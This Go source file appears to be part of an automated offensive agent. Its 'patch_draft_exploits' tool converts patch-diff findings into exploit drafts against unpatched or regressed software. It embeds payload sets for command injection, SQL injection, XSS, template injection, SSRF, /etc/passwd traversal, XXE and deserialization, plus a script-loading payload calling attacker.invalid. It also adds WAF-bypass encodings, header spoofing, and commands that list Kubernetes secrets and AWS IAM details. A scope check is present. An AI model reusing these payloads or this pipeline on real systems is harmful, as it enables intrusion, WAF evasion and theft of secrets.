package agent

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"strings"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/payload"
	actool "github.com/Autumn-27/norma/tool"
)

// ExploitDraft represents a domain-native Stage 2 verification plan (Draft A unpatched/bypass or Draft B regression).
type ExploitDraft struct {
	DraftID          string            `json:"draft_id"`
	DraftKind        string            `json:"draft_kind"` // A_unpatched | B_regression
	Domain           string            `json:"domain"`     // web_plugin | js_bundle | api_schema | cloud_iac | k8s | android_apk | git_repo
	VulnClass        string            `json:"vuln_class"`
	TargetRoute      string            `json:"target_route"`
	Method           string            `json:"method,omitempty"`
	Param            string            `json:"param,omitempty"`
	ParamIn          string            `json:"param_in,omitempty"`
	Payloads         []string          `json:"payloads,omitempty"`
	PathMutations    []string          `json:"path_mutations,omitempty"`
	HeaderMutations  map[string]string `json:"header_mutations,omitempty"`
	PrereqSteps      []map[string]any  `json:"prereq_steps,omitempty"`
	SuccessCriteria  string            `json:"success_criteria,omitempty"`
	StandaloneCmd    string            `json:"standalone_cmd,omitempty"`
	Hypothesis       string            `json:"hypothesis"`
	FindingKind      string            `json:"finding_kind,omitempty"`
	FilePath         string            `json:"file_path,omitempty"`
	SymbolName       string            `json:"symbol_name,omitempty"`
	RecommendedTools []string          `json:"recommended_tools,omitempty"`
}

func recommendedToolsForDomain(domain, findingKind, vulnClass string) []string {
	d := strings.ToLower(strings.TrimSpace(domain))
	switch d {
	case "cloud_iac":
		return []string{"cloud_audit_surface", "patch_execute_loop", "post_exploit_handoff", "forge_verify_chain_pov"}
	case "k8s":
		return []string{"k8s_surface_audit", "cloud_audit_surface", "patch_execute_loop", "post_exploit_handoff"}
	case "android_apk":
		return []string{"mobile_apk_audit", "mobile_frida_hook", "cpg_extract_semantic_slice", "patch_execute_loop"}
	case "browser_extension":
		return []string{"ext_acquire_and_audit", "ext_dynamic_probe", "ext_craft_ipc_fuzz", "patch_execute_loop"}
	case "api_schema":
		return []string{"api_fuzz_start_daemon", "api_recon_route_perm_tree", "web_test_auth_matrix", "patch_execute_loop", "forge_verify_chain_pov"}
	case "web_plugin", "js_bundle":
		return []string{"target_version_recon", "patch_execute_loop", "web_crawl_state_graph", "api_recon_route_perm_tree", "forge_verify_chain_pov"}
	default: // git_repo or generic
		tools := []string{"cpg_extract_semantic_slice", "target_version_recon", "patch_execute_loop", "forge_verify_chain_pov"}
		if strings.EqualFold(vulnClass, "RCE") || strings.Contains(strings.ToLower(findingKind), "regression") {
			tools = append(tools, "forge_concolic_solve_path")
		}
		return tools
	}
}

func draftIDHash(parts ...string) string {
	h := sha256.Sum256([]byte(strings.Join(parts, "|")))
	return "dr_" + hex.EncodeToString(h[:6])
}

func mapFindingToVulnClass(sinkClass, findingKind string) string {
	s := strings.ToUpper(strings.TrimSpace(sinkClass))
	switch s {
	case "CMDI", "RCE":
		return "RCE"
	case "SQLI":
		return "SQLi"
	case "XSS", "ANDROID_WEBVIEW":
		return "XSS"
	case "SSTI":
		return "SSTI"
	case "SSRF":
		return "SSRF"
	case "TRAVERSAL":
		return "traversal"
	case "DESER_XXE":
		return "deserialization"
	case "PROTOTYPE_POLLUTION":
		return "prototype_pollution"
	case "AUTHZ", "MASS_ASSIGNMENT_OR_PARAM", "EXT_MANIFEST", "EXT_IPC":
		return "auth"
	case "EXT_CSP":
		return "XSS"
	default:
		if findingKind == "weakened_check" || findingKind == "removed_guard" {
			return "auth"
		}
		return "generic_invariant"
	}
}

func synthesizeDraftPayloads(sinkClass, findingKind string) (method, param, paramIn string, payloads []string, criteria string) {
	cls := strings.ToUpper(strings.TrimSpace(sinkClass))
	switch cls {
	case "CMDI", "RCE":
		return "POST", "input", "json", []string{";id", "$(echo ARTEX_VERIFY)", "|echo ARTEX_VERIFY"}, "ARTEX_VERIFY"
	case "SQLI":
		return "GET", "id", "query", []string{"' OR '1'='1", "1' AND 1=1-- -", "1' WAITFOR DELAY '0:0:2'--"}, "SQL syntax"
	case "XSS":
		return "GET", "q", "query", []string{`"><svg/onload=alert(1)>`, `<img src=x onerror=alert(1)>`}, "alert(1)"
	case "SSTI":
		return "POST", "template", "json", []string{"{{1337*7331}}", "${1337*7331}", "<%= 1337*7331 %>"}, "9801547"
	case "SSRF":
		return "POST", "url", "json", []string{"http://127.0.0.1/", "__OAST_URL__"}, "root"
	case "TRAVERSAL":
		return "GET", "file", "query", []string{"../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd"}, "root:x:0:0"
	case "PROTOTYPE_POLLUTION":
		return "POST", "payload", "json", []string{`{"__proto__":{"artexPolluted":true}}`, `{"constructor":{"prototype":{"artexPolluted":true}}}`}, "artexPolluted"
	case "DESER_XXE":
		return "POST", "xml", "body", []string{
			`<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>`,
			`{"@type":"java.net.Inet4Address","val":"__OAST_HOST__"}`,
			"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==",
		}, "root:x:0:0"
	case "EXT_MANIFEST", "EXT_IPC":
		return "POST", "message", "json", []string{
			`{"action":"eval","cmd":"id","origin":"https://attacker.invalid"}`,
			`{"type":"ARTEX_IPC_PROBE","url":"javascript:alert(1)"}`,
		}, "ARTEX_IPC_PROBE"
	case "EXT_CSP":
		return "GET", "q", "query", []string{`"><script src="https://attacker.invalid/p.js"></script>`, `javascript:alert(1)`}, "alert(1)"
	case "AUTHZ", "NEW_ENDPOINT", "MASS_ASSIGNMENT_OR_PARAM":
		if findingKind == "weakened_check" {
			return "GET", "id", "query", []string{"1", "..;/admin", `{"role":"admin","is_admin":true}`}, "admin"
		}
		return "POST", "role", "json", []string{`{"role":"admin"}`, `{"is_admin":true}`}, "admin"
	default:
		return "GET", "q", "query", []string{"artex_probe_1", "artex_probe_2"}, "artex_probe"
	}
}

func buildDraftsFromFindingWithIntel(f db.PatchSemanticFinding, targetBaseURL string, tb *TaskBlackboard) []ExploitDraft {
	route := strings.TrimSpace(f.RouteOrEntrypoint)
	if route == "" {
		route = "/"
	}
	vcls := mapFindingToVulnClass(f.SinkClass, f.FindingKind)
	method, param, paramIn, payloads, criteria := synthesizeDraftPayloads(f.SinkClass, f.FindingKind)
	fullTarget := route
	if targetBaseURL != "" && strings.HasPrefix(route, "/") {
		fullTarget = strings.TrimRight(targetBaseURL, "/") + route
	}
	var wafVendor string
	var blocked []string
	var hostBypasses []WinningBypass
	if tb != nil && fullTarget != "" {
		intel := tb.QueryHostIntelligence(extractHostFromRawURL(fullTarget), fullTarget)
		wafVendor = intel.KnownWAF
		hostBypasses = intel.WinningBypasses
		for _, sv := range intel.SuppressedVectors {
			if strings.HasPrefix(sv, "blocked_token:") {
				blocked = append(blocked, strings.TrimPrefix(sv, "blocked_token:"))
			}
		}
	}
	// Enrich draft payloads dynamically with adaptive procedural synthesis + learned host WinningBypasses.
	adaptiveCands := payload.SynthesizeAdaptivePayloads(payload.AdaptiveSpec{
		VulnClass:     strings.ToLower(vcls),
		WAFVendor:     wafVendor,
		BaseValue:     "1",
		TargetHost:    extractHostFromRawURL(fullTarget),
		BlockedTokens: blocked,
	})
	seenP := map[string]bool{}
	var enriched []string
	addUniqueP := func(p string) {
		p = strings.TrimSpace(p)
		if p == "" || seenP[p] {
			return
		}
		seenP[p] = true
		enriched = append(enriched, p)
	}
	for _, p := range payloads {
		addUniqueP(p)
	}
	for idx, ac := range adaptiveCands {
		if idx >= 6 {
			break
		}
		if ac.ConstraintsMet {
			addUniqueP(ac.Payload)
			for _, wb := range hostBypasses {
				if wb.Encoding != "" {
					addUniqueP(payload.TransformWebPayload(ac.Payload, wb.Encoding))
				}
			}
		}
	}
	payloads = enriched

	var out []ExploitDraft
	if f.FindingKind == "added_guard" || f.FindingKind == "removed_guard" || f.FindingKind == "weakened_check" {
		invHint, _ := f.ASTDelta["inversion_hint"].(string)
		var pathMutations []string
		if strings.HasPrefix(route, "/") {
			pathMutations = []string{"..;" + route, route + "%2f", route + "/"}
		}
		headerMutations := map[string]string{
			"X-Original-URL":  route,
			"X-Forwarded-For": "127.0.0.1",
		}
		out = append(out, ExploitDraft{
			DraftID:         draftIDHash("A", f.DomainKind, route, f.SymbolName, f.FindingKind),
			DraftKind:       "A_unpatched",
			Domain:          f.DomainKind,
			VulnClass:       vcls,
			TargetRoute:     fullTarget,
			Method:          method,
			Param:           param,
			ParamIn:         paramIn,
			Payloads:        payloads,
			PathMutations:   pathMutations,
			HeaderMutations: headerMutations,
			PrereqSteps: []map[string]any{
				{"step": 1, "action": "baseline_probe", "method": "GET", "url": fullTarget},
			},
			SuccessCriteria:  criteria,
			Hypothesis:       fmt.Sprintf("Draft A (%s bypass/unpatched): %s (%s)", f.FindingKind, f.SymbolName, invHint),
			FindingKind:      f.FindingKind,
			FilePath:         f.FilePath,
			SymbolName:       f.SymbolName,
			RecommendedTools: recommendedToolsForDomain(f.DomainKind, f.FindingKind, vcls),
		})
	}

	if f.FindingKind == "new_sink_regression" || f.FindingKind == "weakened_check" ||
		f.FindingKind == "schema_drift" || f.FindingKind == "iam_widening" || f.FindingKind == "manifest_exposure" || f.FindingKind == "extension_manifest_widening" {
		cmd := ""
		switch f.DomainKind {
		case "android_apk":
			if strings.Contains(route, "provider:") {
				auth := strings.TrimPrefix(route, "provider:")
				cmd = fmt.Sprintf("adb shell content query --uri content://%s/", auth)
			} else if route != "" {
				cmd = fmt.Sprintf("adb shell am start -n '%s'", route)
			}
		case "browser_extension":
			cmd = "ext_acquire_and_audit / ext_dynamic_probe / ext_craft_ipc_fuzz (check permissions, externally_connectable, web_accessible_resources)"
		case "k8s":
			cmd = "kubectl auth can-i --list && kubectl get pods,secrets --all-namespaces"
		case "cloud_iac":
			cmd = "aws sts get-caller-identity && aws iam get-account-authorization-details"
		}
		out = append(out, ExploitDraft{
			DraftID:     draftIDHash("B", f.DomainKind, route, f.SymbolName, f.FindingKind),
			DraftKind:   "B_regression",
			Domain:      f.DomainKind,
			VulnClass:   vcls,
			TargetRoute: fullTarget,
			Method:      method,
			Param:       param,
			ParamIn:     paramIn,
			Payloads:    payloads,
			PrereqSteps: []map[string]any{
				{"step": 1, "action": "regression_probe", "method": method, "url": fullTarget},
			},
			SuccessCriteria:  criteria,
			StandaloneCmd:    cmd,
			Hypothesis:       fmt.Sprintf("Draft B (regression on patched/unknown): %s %s (%s)", f.FindingKind, f.SinkClass, f.SymbolName),
			FindingKind:      f.FindingKind,
			FilePath:         f.FilePath,
			SymbolName:       f.SymbolName,
			RecommendedTools: recommendedToolsForDomain(f.DomainKind, f.FindingKind, vcls),
		})
	}
	return out
}

func buildDraftsFromFinding(f db.PatchSemanticFinding, targetBaseURL string) []ExploitDraft {
	return buildDraftsFromFindingWithIntel(f, targetBaseURL, nil)
}

// patchDraftExploits synthesizes Stage 2 Draft A + Draft B verification plans across Web/API/Cloud/Android
// and automatically pushes typed seeds to TaskBlackboard and CRSRuntime/APIFuzzManager.
func (t *ToolSet) patchDraftExploits() actool.CoreTool {
	return writeTool(
		"patch_draft_exploits",
		"【Stage 2 双草案验证蓝图生成器（Draft A + Draft B）】基于 Stage 1 语义差分事件或 findings 列表，生成跨 Web/API/Cloud/K8s/Android 的有状态 Draft A（未修复 N-Day / 不完整补丁绕过）与 Draft B（补丁新引入 + 行回归 / 权限扩展 / 暴露组件）草案，并自动推入 TaskBlackboard 与 CRSRuntime/APIFuzzManager。",
		obj(map[string]any{
			"diff_event_id":   intp("可选：patch_diff_events.id（自动读取已落库 semantic findings 并更新草案）"),
			"findings":        map[string]any{"type": "array", "items": map[string]any{"type": "object"}, "description": "可选：patch_semantic_diff 输出的 findings 数组"},
			"target_base_url": str("可选：目标基地址，用于拼接相对路由与生成可执行脚本蓝图"),
		}),
		func(ctx context.Context, input json.RawMessage) (actool.Result, error) {
			var in struct {
				DiffEventID   int64                     `json:"diff_event_id"`
				Findings      []db.PatchSemanticFinding `json:"findings"`
				TargetBaseURL string                    `json:"target_base_url"`
			}
			if err := json.Unmarshal(input, &in); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}
			if strings.TrimSpace(in.TargetBaseURL) != "" {
				if ok, reason := t.authorizeWebTarget(ctx, in.TargetBaseURL); !ok {
					return toolError("【范围安全拦截】" + reason), nil
				}
			}

			findings := in.Findings
			store := getPatchWatchStore(t)
			if len(findings) == 0 && in.DiffEventID > 0 && store != nil {
				dbList, err := store.ListSemanticFindings(ctx, in.DiffEventID)
				if err != nil {
					return toolErrorf("加载差分事件 findings 失败: %v", err), nil
				}
				findings = dbList
			}
			if len(findings) == 0 {
				return toolError("请提供 diff_event_id 或非空 findings 列表"), nil
			}

			var tb *TaskBlackboard
			if t.taskID > 0 {
				tb = GetTaskBlackboard(t.taskID)
			}
			var drafts []ExploitDraft
			var seedPatterns, seedSinks, seedRoutes []string
			hostAssetCache := map[string]int64{}
			for i := range findings {
				built := buildDraftsFromFindingWithIntel(findings[i], in.TargetBaseURL, tb)
				for _, d := range built {
					drafts = append(drafts, d)
					if d.TargetRoute != "" {
						seedRoutes = append(seedRoutes, d.TargetRoute)
					}
					seedSinks = append(seedSinks, d.VulnClass)
					seedPatterns = append(seedPatterns, d.Payloads...)
					if d.DraftKind == "A_unpatched" {
						findings[i].DraftA = map[string]any{
							"draft_id":          d.DraftID,
							"draft_kind":        d.DraftKind,
							"domain":            d.Domain,
							"vuln_class":        d.VulnClass,
							"target_route":      d.TargetRoute,
							"method":            d.Method,
							"param":             d.Param,
							"param_in":          d.ParamIn,
							"payloads":          d.Payloads,
							"path_mutations":    d.PathMutations,
							"header_mutations":  d.HeaderMutations,
							"prereq_steps":      d.PrereqSteps,
							"success_criteria":  d.SuccessCriteria,
							"file_path":         d.FilePath,
							"symbol_name":       d.SymbolName,
							"hypothesis":        d.Hypothesis,
							"recommended_tools": d.RecommendedTools,
							"call_chain":        findings[i].CallChain,
							"ast_delta":         findings[i].ASTDelta,
						}
					} else {
						findings[i].DraftB = map[string]any{
							"draft_id":          d.DraftID,
							"draft_kind":        d.DraftKind,
							"domain":            d.Domain,
							"vuln_class":        d.VulnClass,
							"target_route":      d.TargetRoute,
							"method":            d.Method,
							"param":             d.Param,
							"param_in":          d.ParamIn,
							"payloads":          d.Payloads,
							"prereq_steps":      d.PrereqSteps,
							"success_criteria":  d.SuccessCriteria,
							"standalone_cmd":    d.StandaloneCmd,
							"file_path":         d.FilePath,
							"symbol_name":       d.SymbolName,
							"hypothesis":        d.Hypothesis,
							"recommended_tools": d.RecommendedTools,
							"call_chain":        findings[i].CallChain,
							"ast_delta":         findings[i].ASTDelta,
						}
					}
				}
			}
			// Batch host asset resolution outside the draft generation loop.
			if t.as != nil && t.taskID > 0 && len(seedRoutes) > 0 {
				var uniqDoms []string
				seenDom := map[string]bool{}
				for _, r := range seedRoutes {
					dom := extractHostFromRawURL(r)
					if dom != "" && !seenDom[dom] {
						seenDom[dom] = true
						uniqDoms = append(uniqDoms, dom)
					}
				}
				if ids, aerr := t.as.ResolveHostAssets(t.taskID, uniqDoms, seedRoutes, len(uniqDoms)+4); aerr == nil && len(ids) > 0 {
					for idx, dom := range uniqDoms {
						if idx < len(ids) {
							hostAssetCache[dom] = ids[idx]
						} else {
							hostAssetCache[dom] = ids[0]
						}
					}
				}
			}
			if pg := t.PrimitiveGraph(); pg != nil {
				for _, d := range drafts {
					assetID := hostAssetCache[extractHostFromRawURL(d.TargetRoute)]
					t.persistPrimitive(assetID, Primitive{
						Class:      normalizePrimitiveClass(d.VulnClass),
						Name:       fmt.Sprintf("Patch Draft Hypothesis (%s/%s): %s", d.DraftKind, d.Domain, d.SymbolName),
						Confidence: "inferred",
						SourceNode: t.ownerNode,
						AssetID:    assetID,
						Yields: []Capability{
							{Type: "PATCH_DRAFT", Key: strings.ToUpper(d.VulnClass), Value: d.TargetRoute},
						},
						Context: map[string]any{
							"draft_id":          d.DraftID,
							"draft_kind":        d.DraftKind,
							"domain":            d.Domain,
							"finding_kind":      d.FindingKind,
							"url":               d.TargetRoute,
							"host":              extractHostFromRawURL(d.TargetRoute),
							"recommended_tools": d.RecommendedTools,
							"source_tool":       "patch_draft_exploits",
						},
					}, false)
				}
			}
			if store != nil && in.DiffEventID > 0 {
				_ = store.SaveDiffAnalysis(ctx, in.DiffEventID, "drafted", "", map[string]any{"draft_count": len(drafts)}, findings)
			}
			forwarded := forwardStaticSinksToFuzzers(t, "patch_draft_exploits", seedPatterns, seedSinks, seedRoutes)
			forwardedCloud := 0
			forwardedMobile := 0
			if rt := t.CRSRuntime(); rt != nil {
				for _, d := range drafts {
					switch d.Domain {
					case "cloud_iac", "k8s":
						if rt.QueueCloudSurface(CRSCloudSurface{Kind: d.Domain, Target: d.TargetRoute, Detail: d.Hypothesis, Source: "patch_draft_exploits"}) {
							forwardedCloud++
						}
					case "android_apk":
						if rt.QueueMobileTarget(CRSMobileTarget{URL: d.TargetRoute, Package: d.SymbolName, Source: "patch_draft_exploits"}) {
							forwardedMobile++
						}
					}
				}
			}

			return jsonResult(map[string]any{
				"status":                   "drafted",
				"diff_event_id":            in.DiffEventID,
				"exploitation_mode":        t.EffectiveExploitationMode(),
				"draft_count":              len(drafts),
				"drafts":                   drafts,
				"forwarded_to_fuzzers":     forwarded,
				"forwarded_cloud_surfaces": forwardedCloud,
				"forwarded_mobile_targets": forwardedMobile,
			})
		},
	)
}
